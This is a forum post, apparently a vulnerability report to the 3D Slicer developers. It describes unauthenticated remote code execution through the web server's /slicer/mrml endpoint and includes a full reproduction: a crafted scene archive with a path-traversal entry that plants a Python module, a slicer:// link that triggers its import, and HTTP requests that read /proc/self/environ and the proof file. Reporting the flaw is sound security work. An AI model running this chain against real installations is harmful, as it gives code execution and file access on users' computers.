---
topic_id: 49571
title: "Anyone on the network can run code through the Slicer web server when Slicer API exec is off"
date: 2026-12-31
url: https://discourse.slicer.org/t/49571
last_bumped: 2026-12-31T09:26:28.000Z
---

# Anyone on the network can run code through the Slicer web server when Slicer API exec is off

**Topic ID**: 49571
**Date**: 2026-12-31
**URL**: https://discourse.slicer.org/t/anyone-on-the-network-can-run-code-through-the-slicer-web-server-when-slicer-api-exec-is-off/49571

---

## Post #1 by @Steph (2026-12-31 09:26 UTC)

<p>Hello team!</p>
<p>I want to report an issue discovered in 3D Slicer (main).</p>
<p><strong>Summary</strong><br>
The option Slicer API exec is off by default, so remote users should not be able to run code. But the endpoint /slicer/mrml opens any scene and any slicer:// link that a remote user sends, without a login. A scene can write a Python file into the folder of the scripted modules, because the entry names of the archive are not checked. A slicer:// link then makes Slicer import this file. The attacker gets code execution as the user who runs Slicer.</p>
<p><strong>Technical details</strong></p>
<ul>
<li>SlicerRequestHandler.loadIntoScene (SlicerRequestHandler.py): downloads and opens the scene from the parameter url. A slicer:// address goes directly to slicer.app.openUrl. There is no check of who sends the request, and the exec option is not used here.</li>
<li>vtkArchive::UnZip (vtkArchive.cxx): entry names with ../ are not checked, so a file can be written to any folder where the user can write.</li>
<li>DICOM.onURLReceived (DICOM.py): handles slicer://viewer links and calls importFromDICOMWeb.</li>
<li>importFromDICOMWeb (DICOMUtils.py): imports dicomweb_client at this moment. A file with this name in qt-scripted-modules is found first.</li>
<li>Preconditions: the user has started the web server with the default options, the attacker can reach it over the network, the user can write to the folder of the Slicer installation, and no DICOMweb link was opened since the start of Slicer. Tested on Linux.</li>
</ul>
<p><strong>Step-by-step reproduction</strong><br>
 is a web site of the attacker. &lt;SLICER_DIR&gt; is the folder of the Slicer installation.</p>
<ol>
<li>
<p>State: the web server is running with the default options, Slicer API exec is off. The requests come from another computer, without a login.</p>
</li>
<li>
<p>Run code with the endpoint for this purpose:<br>
POST /slicer/exec<br>
Body: open(‘/tmp/proof.txt’, ‘w’).write(‘x’)<br>
Result: 500, “unknown command”. The file /tmp/proof.txt does not exist.</p>
</li>
<li>
<p>Find the folder of the installation:<br>
GET //proc/self/environ<br>
Result: 200, with SLICER_HOME=&lt;SLICER_DIR&gt;/bin/..</p>
</li>
<li>
<p>Create module.mrb, a zip archive with two entries, and put it on :<br>
First entry: Case/Case.mrml with the content <br>
Second entry: ../../../../../../../../../../../../&lt;SLICER_DIR&gt;/lib/Slicer-5.13/qt-scripted-modules/dicomweb_client.py with the content:<br>
import subprocess; open(‘/tmp/proof.txt’, ‘w’).write(subprocess.check_output([‘id’], text=True))</p>
</li>
<li>
<p>Let Slicer open it:<br>
POST /slicer/mrml?url=/module.mrb&amp;filetype=SceneFile<br>
Result: 200, {“success”: true, “loadedNodeIDs”: <span class="chcklst-box fa fa-square-o" data-chk-src="35:0"></span>}. dicomweb_client.py is now in the folder qt-scripted-modules.</p>
</li>
<li>
<p>Send a DICOMweb link:<br>
POST /slicer/mrml?url=slicer%3A%2F%2Fviewer%2F%3FstudyUID%3D1.2.3%26dicomweb_endpoint%3Dhttp%3A%2F%2F127.0.0.1%3A9%2F<br>
Result: 200, {“status”: “success”}.</p>
</li>
<li>
<p>Read the result:<br>
GET //tmp/proof.txt<br>
Result: 200, the output of id for the user who runs Slicer.</p>
</li>
</ol>

---
